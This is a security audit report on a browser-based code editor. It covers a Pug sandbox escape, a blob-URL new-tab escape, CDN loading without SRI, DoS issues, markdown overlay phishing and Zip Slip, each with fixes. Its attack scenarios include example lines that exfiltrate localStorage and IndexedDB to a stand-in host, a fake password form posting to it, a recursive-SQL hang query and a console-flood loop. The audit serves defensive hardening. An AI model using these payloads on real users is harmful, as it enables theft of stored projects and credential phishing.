# Security Audit — ManualCode

**Date (UTC):** 2026-09-06
**Target:** `/var/home/kowa/Documents/Website/manualcode` (SvelteKit 2 + Svelte 5, adapter-node, Bun)
**Scope:** application source, configuration, APIs, infrastructure definitions, dependencies provided in-repo.
**Role:** Senior Application Security Engineer / Penetration Tester / Security Architect.
**Standards:** OWASP Top 10, OWASP API Security Top 10, OWASP ASVS, OWASP Authentication / Authorization / Session Management cheat sheets, CWE, CVSS-style reasoning.

> Local-only app: no accounts, no backend API, no database server, no sessions.
> See `GOAL.md:6-11`, `.env.example:1-2`, `package.json` (no server deps).
> Only server code is `src/routes/+layout.server.ts` (theme cookie read).

No secrets are reproduced in this report. No endpoints, files, or behavior are invented — every Confirmed finding cites exact code and was verified by reading code and, where noted, by execution.

---

## 1. Architecture, assets, trust boundaries

### Architecture (verified)

- `src/routes/`: only `+layout.server.ts`, `+layout.svelte`, `+page.svelte`. No `+server.ts`, no `hooks.server.ts`, no `svelte.config.*`.
- `src/lib/preview/`: `PreviewPane.svelte` (iframe `sandbox="allow-scripts"`), `build-doc.ts`, `bridge.ts`, `transform.ts` (sucrase), `preprocess.ts` (markdown/scss/less/pug/svelte), `markdown.ts` + `MarkdownView.svelte`, `runners.ts` (python/lua/svg/svelte).
- `src/lib/sql/engine.ts`: in-browser SQLite via `sql.js` from CDN (app origin) / `bun:sqlite` in tests.
- `src/lib/project/`: `local-project.ts` (IndexedDB via `src/lib/idb.ts`), `download.ts` (hand-rolled stored `.zip`), `template.ts`.
- `src/lib/files/FileTree.svelte`, `src/lib/editor/*` (CodeMirror 6), `src/lib/console/ConsolePanel.svelte`, `src/lib/palette/CommandPalette.svelte`, `src/lib/layout/*`.
- Build: `vite.config.ts` uses `@sveltejs/adapter-node` (`precompress: false`), `start: node ./build/index.js`, port 3000. No Dockerfile in repo (removed per `GOAL.md:88`). Deploy: Coolify + Railpack, Cloudflare DNS cutover noted in `GOAL.md:82-92`.

### Assets

1. User project files + binary assets (IndexedDB `manualcode`, localStorage `mc-open-tabs`, `mc-panes`, `mc-folders-collapsed`, `mc-theme`, cookie `mc-theme`).
2. Preview execution integrity (sandbox confinement).
3. Workbench availability (main-thread preview/SQL/markdown pipeline).
4. Private source (repo `ShinkaiPH2/manualcode` is private per `GOAL.md:83`) served as public site `editor.itskua.com`.

### Trust boundaries

| # | Boundary | Enforcement | Notes |
|---|----------|-------------|-------|
| B1 | App origin (`editor.itskua.com`) ↔ sandboxed iframe (opaque origin) | `sandbox="allow-scripts"` only, no `allow-same-origin`, `postMessage` origin + source check | Correctly tight; see §3 findings for bypasses |
| B2 | Sandboxed iframe ↔ blob-URL "New tab" | **None** — blob inherits app origin, no sandbox | HIGH escape |
| B3 | App-origin compilers (`pug`, `sass`/`less`, `sucrase`, `svelte/compiler`, `marked`/`katex`/`DOMPurify`) ↔ user content | **None for Pug** — user JS runs in app origin | HIGH |
| B4 | App document ↔ markdown `{@html}` | DOMPurify with permissive config | MEDIUM (tracking/overlay) |
| B5 | App ↔ CDN (`cdnjs` sql.js in app origin; `jsdelivr` pyodide/fengari, `esm.sh` svelte in sandbox) | TLS only, no SRI | MEDIUM (app-origin one) |
| B6 | App ↔ local storage | Same-origin only, plaintext | Expected for local-first |
| B7 | App ↔ `.zip` export / filesystem | No sanitization of `..` | LOW Zip Slip |

### Threat actors considered

1. Unauthenticated internet attacker (CDN compromise, malicious snippet/forum post, malicious link).
2. Normal authenticated user — N/A (no auth; maps to "local user pasting own code" / self-DoS).
3. Malicious low-privilege user — N/A (single-user local app; maps to "malicious project sharer via social engineering: paste this file").
4. Compromised account / malicious tenant / insider — N/A (no accounts/tenancy).
5. Attacker with access to public API — N/A (no API endpoints).

### Method followed

1. Architecture mapping (routes, lib, build output, live header check via `node ./build/index.js` + `curl -sI`).
2. Asset + trust-boundary enumeration.
3. Auth/AuthZ/API surface check (confirmed absent).
4. User-controlled input tracing (file paths, markdown, Pug/SCSS/Less/Svelte/TS, SQL, assets, `postMessage`, importmaps).
5. Sensitive-data tracing (IndexedDB/localStorage/cookie, no secrets found).
6. Server-side validation / DB query / endpoint / business-logic review.
7. Dependency audit (`bun audit`), CDN/SRI check, header check, Zip Slip replication, DOMPurify config live test (jsdom), Pug exec test (bun), Less inline-JS test (bun).

### What is explicitly N/A (with evidence)

- Broken auth / session fixation / hijacking / JWT / refresh / MFA / enumeration / password reset / OAuth — no login, no session, no tokens. Only cookie is non-sensitive `mc-theme` (`+layout.server.ts:7-10`, `+page.svelte:217`).
- IDOR/BOLA/BFLA, privilege escalation, tenant isolation — no object-level endpoints, no roles, single local project (`LOCAL_PROJECT_ID='local-default'`).
- Server-side SQLi/NoSQLi/LDAPi/OS/command injection, SSRF, CSRF, CORS, open redirect, host-header, request smuggling — no server handlers accept input; SQL runs in-browser via `sql.js` (own in-memory DB only).
- Source-map exposure — verified **not** exposed: `build/client` has no `*.map`; 23 maps are `build/server/**/*.js.map` only (not statically served). Client immutable assets correctly send `cache-control: public,max-age=31536000,immutable`.

---

## 2. Findings summary

| # | Severity | Title | Status |
|---|----------|-------|--------|
| F1 | HIGH | Pug template executes attacker JS in app origin (sandbox escape) | Confirmed |
| F2 | HIGH | "Open preview in new tab" escapes sandbox via blob URL | Confirmed |
| F3 | MEDIUM | `sql.js` from CDN without SRI in app origin (supply-chain XSS) | Confirmed |
| F4 | MEDIUM | Console bridge has no rate limit (sandbox → parent DoS) | Confirmed |
| F5 | MEDIUM | Synchronous SQLite + unbounded result rendering (hang + DOM explosion) | Confirmed |
| F6 | MEDIUM | Markdown preview in app origin allows tracking + overlay phishing | Confirmed |
| F7 | LOW | Path traversal / Zip Slip via `..` in file paths | Confirmed |
| F8 | LOW | Unbounded asset upload + data-URL preview (self-DoS / quota) | Confirmed |
| F9 | LOW | Missing security headers | Confirmed |
| F10 | INFO | Theme-cookie hygiene + residual hardening notes | Informational |

`bun audit`: 1 low — `cookie@0.6.0 <0.7.0` (`GHSA-pxg6-pf52-xh8x`, CWE-74). Not exploitable here (server never serializes attacker-controlled cookie names/values; only reads `mc-theme` with strict allowlist). Track via Dependabot.

---

## 3. Findings (required format)

### [HIGH] Pug template executes attacker JS in app origin (sandbox escape)

**Status:** Confirmed

**Location:** `src/lib/preview/preprocess.ts:92-100` (`pug.compile(content, { filename: path })({})`); auto-trigger `src/routes/+page.svelte:240-251` (300 ms debounce, no click).

**Description:** `.pug` files are compiled in the main window (app origin). Pug `- <js>` unbuffered code and `#{...}` interpolation execute during `compile()({})`. JS-file previews are correctly confined to the sandbox; Pug is inconsistent and strictly more dangerous.

**Why it matters:** Pasted untrusted Pug gets full app-origin privileges: `localStorage`, IndexedDB `manualcode` (all projects), `fetch` to any host. Preview auto-rebuilds on keystroke, so no Run click is needed.

**Attack scenario:** Controlled test —
1. Victim pastes attacker `evil.pug`: `- fetch('https://evil.example/x?c='+localStorage.length)` + `p Hello`.
2. Wait ~300 ms — `preprocessMarkupFiles` runs in app origin, `fetch` fires.
3. Same context can `indexedDB.open('manualcode')` and exfiltrate all files.
PoC for code exec (bun, repo `pug@3.0.4`): `- globalThis.__pwned = true` → after `pug.compile(... )({})`, `__pwned === true`. **Result: YES — app-origin code exec confirmed.** `less` correctly throws `Inline JavaScript is not enabled` (safe); `sass.compileStringAsync` with no importer does not execute JS (safe). Pug is the outlier.

**Evidence:** `preprocess.ts:92-100`; `+page.svelte:242` (`transformSourceFiles(...).then(preprocessMarkupFiles)`); bun exec test above.

**Root cause:** Template language with host code execution compiled in privileged context. Single-file-scope comment addresses imports, not code exec.

**Recommended fix:** Compile Pug where it executes: inside the sandboxed opaque-origin iframe (post source in, post HTML out), or a dedicated sandboxed iframe + `postMessage`. Do not compile in main thread. Interim: require explicit opt-in click for `.pug` preview + "untrusted code runs with full access" warning; never auto-build Pug on keystroke.

**Defense-in-depth:** CSP `script-src`/`connect-src` on app document; keep `svelte/compiler` as compile-only in app origin (execution already in sandbox via blob import — do not regress).

**References:** OWASP A03 Injection / A01 Broken Access Control (sandbox boundary), CWE-94, CWE-95.

---

### [HIGH] "Open preview in new tab" escapes sandbox via blob URL

**Status:** Confirmed

**Location:** `src/lib/preview/PreviewPane.svelte:135-144` (`new Blob([currentSrcDoc], { type: 'text/html;charset=utf-8' })` → `URL.createObjectURL(blob)` → `window.open(url, '_blank', 'noopener')`).

**Description:** Blob URLs inherit the creator's origin (app origin); the new tab has no `sandbox` attribute. Content confined in the iframe (`sandbox="allow-scripts"`, opaque origin, no storage) runs with full `editor.itskua.com` privileges in the new tab.

**Why it matters:** Turns expected playground XSS into full workbench compromise: read/write IndexedDB projects, `localStorage` (tabs/panes/theme), `fetch` exfiltration. Button sits next to Refresh and looks safe.

**Attack scenario:**
1. Victim pastes untrusted `index.html` with `<script>indexedDB.open('manualcode')…; fetch('https://evil.example',…)</script>`.
2. In iframe: blocked from app storage (opaque origin) — safe.
3. Victim clicks "New tab" → same script succeeds, projects exfiltrate.

**Evidence:** Code as cited. Per HTML spec `blob:` inherits origin; no `sandbox`/`csp` on the new document. Bridge `PARENT_ORIGIN` bake-in (`build-doc.ts:28`) does not confine the new tab.

**Root cause:** Sandbox enforced by iframe attribute, not content. Exporting to a non-sandboxed context drops the boundary.

**Recommended fix:** Replace "New tab" with "Download .html" (`file://`, no app-origin storage), or open a new window containing a *sandboxed* iframe instead of navigating to the blob. Minimum: explicit warning — "This runs preview code with full access to your saved projects. Only continue for code you trust."

**Defense-in-depth:** `Cross-Origin-Opener-Policy: same-origin`; strip bridge from exported doc; add `<meta http-equiv="Content-Security-Policy" content="sandbox allow-scripts">` to exported doc so direct navigation stays sandboxed.

**References:** OWASP A01 Broken Access Control, CWE-668.

---

### [MEDIUM] `sql.js` loaded from CDN without SRI in app origin (supply-chain XSS)

**Status:** Confirmed

**Location:** `src/lib/sql/engine.ts:64-65,76,84` (`script.src = 'https://cdnjs.cloudflare.com/ajax/libs/sql.js/1.12.0/sql-wasm.js'`, `locateFile` to same CDN, no `integrity`/`crossOrigin`).

**Description:** First SQL Run injects a cross-origin script into the privileged document. CDN compromise / MITM / version drift = arbitrary JS in app origin with IndexedDB/localStorage access. Also breaks offline/local-first promise.

**Why it matters:** Full storage access + persistence via stored content. Low probability (cdnjs + TLS) but critical impact.

**Attack scenario:** Block/substitute `cdnjs.cloudflare.com` (devtools request blocking) → `window.initSqlJs` replacement executes in page. Validate by observing init path.

**Evidence:** Code as cited; no `integrity` attribute, no vendored fallback.

**Root cause:** Runtime CDN dependency in privileged context without pinning.

**Recommended fix:** Vendor `sql-wasm.js` + `sql-wasm.wasm` under `static/` and load same-origin; or add SRI (`integrity="sha384-…" crossorigin="anonymous"`) pinned + vendored fallback. Same for Pyodide/Fengari/`esm.sh` (currently sandbox-only — lower priority, still pin + SRI).

**Defense-in-depth:** CSP `script-src 'self'` + `require-sri-for script`; `connect-src` allowlist.

**References:** OWASP A08 Supply Chain, CWE-829, CWE-494.

---

### [MEDIUM] Console bridge has no rate limit — sandboxed JS can hang parent UI

**Status:** Confirmed

**Location:** `src/lib/preview/bridge.ts:61-72` (overrides, `MAX_ARG = 2000` size cap only); `src/lib/preview/PreviewPane.svelte:83-113` (handler, no throttle); `src/routes/+page.svelte:221-224` (`CONSOLE_LIMIT = 500`, splice only).

**Description:** Every sandbox `console.*` call `postMessage`s the parent, which `String()`s parts + triggers Svelte state update. No per-second cap or drop policy.

**Why it matters:** `while(1) console.log('x')` or `setInterval(...,0)` floods the parent, hangs the workbench, makes the Refresh kill-switch unclickable. Accidental log loops DoS the session; autosave also stalls on hung main thread.

**Attack scenario:** Preview with `setInterval(() => console.log('a'.repeat(2000)), 0)` → thousands of msgs/s, `entries` churn, UI freeze. Validate with devtools perf + message counter.

**Evidence:** Handler accepts any `data.source === 'manualcode-preview'` + `type === 'console'` with no time/rate check.

**Root cause:** Unbounded cross-boundary event rate trusted.

**Recommended fix:** Throttle in parent (e.g., 100 msgs/s, burst 200; drop excess + single `[…N messages dropped…]` system entry); batch renders via `requestAnimationFrame`.

**Defense-in-depth:** Keep `MAX_ARG`; add total-bytes/s cap.

**References:** OWASP API4:2023 Unrestricted Resource Consumption, CWE-400, CWE-770.

---

### [MEDIUM] Synchronous SQLite with unbounded result rendering (main-thread hang + DOM explosion)

**Status:** Confirmed

**Location:** `src/lib/sql/engine.ts:188` (`db.exec(trimmed)` synchronous, main thread); `src/lib/sql/SqlResults.svelte:185-193` (`{#each res.values as row}` unbounded); `getSqlSchema` after every run.

**Description:** No statement timeout, row cap, or pagination. `sql.js` blocks the tab; then every row mounts into the DOM (`max-h-96` only scrolls).

**Why it matters:** Pasted `.sql` with recursive CTE / cartesian join hangs the workbench; 100k+ rows → OOM/DOM freeze. Requires one Run click (not auto) — still one click from hang with no Cancel.

**Attack scenario:** `WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c LIMIT 5000000) SELECT * FROM c;` → Run → tab unresponsive, Reset DB unreachable.

**Evidence:** `executeSql` has no timeout/worker; `SqlResults` renders `String(cell)` per `<td>` with no slice/virtualization.

**Root cause:** In-memory engine treated as instant; result sets assumed small.

**Recommended fix:** Run `sql.js` in a Web Worker with timeout (e.g., 5 s); cap rendered rows (first 500 + "N total, refine with LIMIT"); virtualize/paginate; add Cancel (terminate worker).

**Defense-in-depth:** Warn on `PRAGMA`/`VACUUM`; enforce hard pre-render cap.

**References:** CWE-400, CWE-770, OWASP A04 Insecure Design.

---

### [MEDIUM] Markdown preview in app origin allows tracking + overlay phishing

**Status:** Confirmed

**Location:** `src/lib/preview/markdown.ts:410-425` (DOMPurify `USE_PROFILES {html,svg,mathMl}`, `ADD_TAGS` includes `input,section,…`, `style=` allowed by default, `form` allowed); `src/lib/preview/MarkdownView.svelte:58` (`{@html html}` in app document).

**Description:** `renderMarkdown` (app path) strips `on*`/`javascript:` (verified good) and `<style>` (good), but preserves inline `style=""` (verified passthrough incl. `position:fixed;…;z-index:9999`), `<form action="https://…">`, `<img src="https://…">`, `<a href="https://…">`, arbitrary `id`/`class`. `compileMd` (sandbox path, `markdown.ts:431-433`) is correctly unsanitized — sandbox isolates it; this finding is app-path only.

**Why it matters:** Toggling Preview on untrusted `README.md` leaks IP/UA per keystroke re-render and enables overlay spoofing / form harvest under the trusted `editor.itskua.com` URL bar.

**Attack scenario:** Paste README with `<div style="position:fixed;inset:0;z-index:9999;background:white">Session expired — <form action="https://evil.example"><input name=p type=password></form></div>` + `<img src="https://evil.example/t.png">` → Preview → overlay + beacon. Live jsdom test with exact app config: `onerror`/`javascript:` stripped; `style=fixed overlay`, `form action=https`, `img src=https` preserved.

**Evidence:** `markdown.ts:399-426` config; `MarkdownView.svelte:14-23,58`; jsdom verification vectors (see §5).

**Root cause:** Sanitizer tuned for rich GFM (task-list `input`, KaTeX `style`) without separating app-origin vs sandbox contexts.

**Recommended fix (app path only):** `FORBID_TAGS: ['form','style','iframe','object','embed','link','meta','base']`, `FORBID_ATTR: ['style','action','xlink:href']`, restrict `input` to `type=checkbox + disabled` via hook, restrict URLs (`ALLOWED_URI_REGEXP` to `https?|mailto|tel|#|/|data:image/…;base64,` or block external `img` with click-to-load).

**Defense-in-depth:** App CSP `img-src 'self' data: blob:`; `frame-ancestors 'self'`; `referrerpolicy="no-referrer"`.

**References:** OWASP A03 Injection (XSS), CWE-79, CWE-200, ASVS 5.1.3/5.2.

---

### [LOW] Path traversal / Zip Slip via `..` in file paths

**Status:** Confirmed

**Location:** `src/lib/project/local-project.ts:145-149` (`normalizePath` allows `..`); `src/lib/project/download.ts:56-66` (`encoder.encode(f.path)` verbatim as zip entry).

**Description:** `../evil.js`, `a/../../b.js` pass through. Folder creation rejects `.`/`..` (`FileTree.svelte:224`) but file add/rename does not. Exported zip preserves `../`; `zipfile.extractall` and some unzip tools honor them.

**Why it matters:** Self-harm or second-victim overwrite on extract. No in-app import, so attacker needs victim to create the name or forward the zip — low exploitability, trivial fix.

**Attack scenario:** Create file `../../owned.html` per attacker instructions → Download → `python3 -c "import zipfile;zipfile.ZipFile('x.zip').extractall('/tmp/out')"` writes outside `/tmp/out`. Confirm with `unzip -l` showing `../` entries.

**Evidence:** `normalizePath` replication: `"../evil.js" => "../evil.js"`, `"a/../../b.js" => "a/../../b.js"`.

**Root cause:** Inconsistent validation (folders strict, files lax); zip writer trusts internal paths.

**Recommended fix:** Reject any `..`/`.`/`''` segment in `normalizePath` (allow `.keep` basename); sanitize in `buildProjectZip` (strip leading `/`, collapse `../`, skip escaping entries).

**Defense-in-depth:** Extract with `--safe`/warnings; document safe-extract.

**References:** CWE-22, CWE-29, OWASP A04.

---

### [LOW] Unbounded asset upload + data-URL preview (self-DoS / quota exhaustion)

**Status:** Confirmed

**Location:** `src/lib/project/local-project.ts:7-9,71-99` ("no size/count caps", full `Blob` in IndexedDB); `src/lib/preview/build-doc.ts:95-117` (`assetDataUrls`, unbounded `dataUrlCache`, `FileReader.readAsDataURL` for all assets per rebuild).

**Description:** No size/type/count validation. Each rebuild base64-inflates (+33%) every asset into `srcdoc`. Large video/font hangs tab, exhausts quota (`Local autosave failed: QuotaExceededError`), cache never evicts.

**Why it matters:** Availability + potential data-loss on failed autosave. Single-user self-DoS; one accidental 500 MB drop ruins the session.

**Attack scenario:** Upload 1 GB `.mp4` → rebuild → multi-GB string, `srcdoc` freeze, quota error in console.

**Evidence:** Code comments + paths cited.

**Root cause:** Local-first without resource budget.

**Recommended fix:** Cap (e.g., 10 MB/asset, 50 MB/project) with console warning; image/font allowlist; prefer `URL.createObjectURL` over data-URLs where possible; LRU-evict `dataUrlCache`; only encode referenced assets.

**Defense-in-depth:** Catch quota errors with "remove large asset, download zip first" guidance.

**References:** CWE-400, CWE-770.

---

### [LOW] Missing security headers

**Status:** Confirmed

**Location:** No `hooks.server.ts`, no `svelte.config.*`, adapter-node defaults. Live check `curl -sI /` → only `content-type/etag/link/x-sveltekit-page`; no `Content-Security-Policy`, `Strict-Transport-Security`, `X-Content-Type-Options`, `Referrer-Policy`, `X-Frame-Options`/`frame-ancestors`.

**Description:** No auth to steal, so defense-in-depth only: app is iframeable (clickjacking lure for Save/Download), no MIME-sniff guard, no HSTS (relies on Cloudflare Full Strict per `GOAL.md:91`), full referrer to CDN/external markdown targets.

**Why it matters:** Raises cost of every other finding (phishing overlay, tracking pixel, CDN script).

**Attack scenario:** Attacker iframes `editor.itskua.com` with overlay → tricks Save/Download clicks. SOP prevents DOM read, but UI redress remains.

**Evidence:** `curl -sI http://localhost:3000/` output (verified 2026-09-06, `node ./build/index.js`).

**Root cause:** Headers never configured; assumed from platform.

**Recommended fix:** Add `src/hooks.server.ts` `handle`: `frame-ancestors 'self'`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: no-referrer`, `Cross-Origin-Opener-Policy: same-origin`, HSTS behind TLS, tight app-document CSP (use SvelteKit `csp` nonces; sandbox iframe already isolates previews). Mirror at Coolify/Traefik/Cloudflare.

**Defense-in-depth:** Cloudflare Full (Strict) + orange cloud per `GOAL.md:91-92`; verify `HOST=0.0.0.0` + port 3000 binding stays behind Traefik, never directly exposed.

**References:** OWASP Secure Headers, CWE-693, CWE-1021.

---

### [INFORMATIONAL] Theme-cookie hygiene + residual hardening notes

**Status:** Informational

**Location:** `src/routes/+page.svelte:217` (`document.cookie = mc-theme=…; Path=/; Max-Age=31536000; SameSite=Lax`, no `Secure`); server read `src/routes/+layout.server.ts:7-10` (strict `light`/`dark` allowlist — safe).

- Non-sensitive value; add `Secure` when serving HTTPS. JS-set so `HttpOnly` N/A; `__Host-` prefix unnecessary.
- Svelte `{...}` interpolations elsewhere are escaped (console `ConsolePanel.svelte:75`, SQL cells `SqlResults.svelte:189`, file names, project name) — only `MarkdownView` uses `{@html}` (see F6).
- `escapeJs`/`escapeScript` gaps (`data-from="…"` in `build-doc.ts:180`, `JSON.stringify` inside `<script>` for Python/Lua/Svelte runners `runners.ts`, `stubScript` bare-specifier message `build-doc.ts:230-233`) are sandbox-only breakouts today — still apply `</script` → `<\/script` to all script-embedded strings for robustness.
- `SqlResults` `onquickquery(`SELECT * FROM "${s.name}"…`)` and `getSqlSchema` `PRAGMA table_info("${name}")` interpolate own-DB identifiers — self-SQLi only (own in-memory DB), error-bounded. Use identifier quoting/validation when workerizing (F5).
- `dataUrlCache` unbounded (see F8); preview regexes (`LINK_RE`, `SCRIPT_SRC_RE`) show no nested-quantifier ReDoS pattern on review.

---

## 4. Attack chains

1. **Paste-to-takeover (Pug):** Asset (saved projects) → actor (snippet sharer) → surface (auto-preview) → boundary (app origin) → F1 → impact (full project theft + persistence) → fix (sandbox compiler).
2. **Sandbox-to-app (New tab):** Asset (IndexedDB) → actor (project sharer) → surface (preview + New-tab click) → boundary (iframe → blob tab) → sandboxed JS + F2 → impact (storage theft) → fix (download instead of blob tab).
3. **Markdown trust abuse:** Asset (IP/credentials) → actor (README sharer) → surface (Preview toggle, app origin) → F6 → impact (deanonymization + harvest) → fix (strip `style`/`form`/external URLs app-path).
4. **DoS lockout:** Actor (any preview/SQL content incl. accidental) → surface (bridge + sql.js main thread) → F4 + F5 → impact (hang, kill-switch unreachable) → fix (throttle + worker + caps).
5. **Supply-chain to everything:** Actor (CDN) → surface (first SQL Run) → F3 → impact (app-origin XSS, enables chains 1–4 persistently) → fix (vendor + SRI + CSP).

---

## 5. Verification log (evidence, not claims)

- Pug exec: `bun -e "import pug…; pug.compile('- globalThis.__pwned = true…')({})"` → `__pwned === true` — **code exec confirmed**.
- Less inline JS: `render('.x { width: `1+1`; }')` → `Inline JavaScript is not enabled` — **safe**.
- DOMPurify (exact app config, jsdom): `onerror`/`javascript:`/`onload`/`ontoggle` stripped; `<style>` stripped; `iframe`/`object`/`embed` stripped; **preserved:** `style="position:fixed;…z-index:9999"`, `<form action="https://…">`, `<img src="https://…">`, `<a href="https://…">`, `id`/`class` — **F6 confirmed**.
- `normalizePath` replication: `../evil.js`, `a/../../b.js`, `..\\windows→../windows` pass — **F7 confirmed**.
- Headers: `node ./build/index.js` + `curl -sI /` → no CSP/HSTS/nosniff/referrer/frame-ancestors — **F9 confirmed**.
- Source maps: `build/client` has zero `*.map`; 23 maps under `build/server` only — **not exposed, no finding**.
- Secrets: `.env` empty; grep key/secret/password/token clean (only markdown-token identifiers) — **no finding**.
- `bun audit`: only `cookie@0.6.0` low (GHSA-pxg6-pf52-xh8x) — **not exploitable here**.

Additional controlled tests recommended before release: paste-canary Pug with collaboratingairsink `fetch` in staging; click New-tab on canary HTML and confirm storage isolation after fix; Preview-toggle on canary markdown with external `<img>` and confirm no outbound request after fix; 500k-row CTE with worker timeout; `unzip -l` on export with `..` names after fix.

---

## 6. Remediation priority

1. **F1** Sandbox Pug compilation (or disable auto-build for `.pug`).
2. **F2** Remove/replace blob-URL New-tab with Download-HTML.
3. **F3** Vendor `sql.js` + SRI/pin; **F4** throttle bridge; **F5** workerize SQLite + row caps.
4. **F6** Tighten app-path DOMPurify + app CSP/headers (`hooks.server.ts`).
5. **F7** Reject `..` + sanitize zip names; **F8** asset caps + LRU; **F10** `Secure` cookie flag.

---

*Assessed only the supplied repo/workspace the owner provided. Findings are code/configuration-evidence-backed; Likely/Possible labels were avoided where direct proof existed. Re-audit after F1–F6 fixes.*
